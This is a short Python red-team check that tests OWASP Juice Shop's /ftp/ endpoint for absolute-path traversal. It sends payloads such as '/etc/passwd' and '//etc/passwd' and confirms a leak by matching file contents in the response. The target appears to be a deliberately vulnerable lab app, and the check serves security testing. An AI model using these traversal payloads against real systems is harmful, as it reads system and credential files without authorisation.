from redteam.transport.client import TransportClient


def verify_ftp_absolute_path_bypass(base_url: str, run_id: str = "RUN-2026-001") -> dict:
    """
    Confirms an absolute-path traversal bypass only when a request using an
    ABSOLUTE filesystem path (not ../ relative traversal) returns content
    from outside the /ftp/ directory — distinct from the relative traversal
    check, since some filters block '../' but forget to block a leading
    '/' that escapes the intended base directory outright.
    """
    client = TransportClient(run_id)

    # Attempt to directly reference an absolute path on the container's FS.
    attempts = {
        "absolute_etc_passwd": "/etc/passwd",
        "absolute_package_json": "/juice-shop/package.json",
        "double_slash_bypass": "//etc/passwd",
    }

    results = {}
    for name, payload in attempts.items():
        resp = client.request("GET", f"{base_url}/ftp/{payload}")
        body = resp.text
        looks_like_passwd = "root:" in body and ":0:0:" in body
        looks_like_package_json = '"name"' in body and '"version"' in body and "juice-shop" in body.lower()
        results[name] = {
            "status_code": resp.status_code,
            "confirmed": looks_like_passwd or looks_like_package_json,
            "body_preview": body[:200],
        }

    client.close()
    any_confirmed = any(r["confirmed"] for r in results.values())
    return {"any_confirmed": any_confirmed, "results": results}
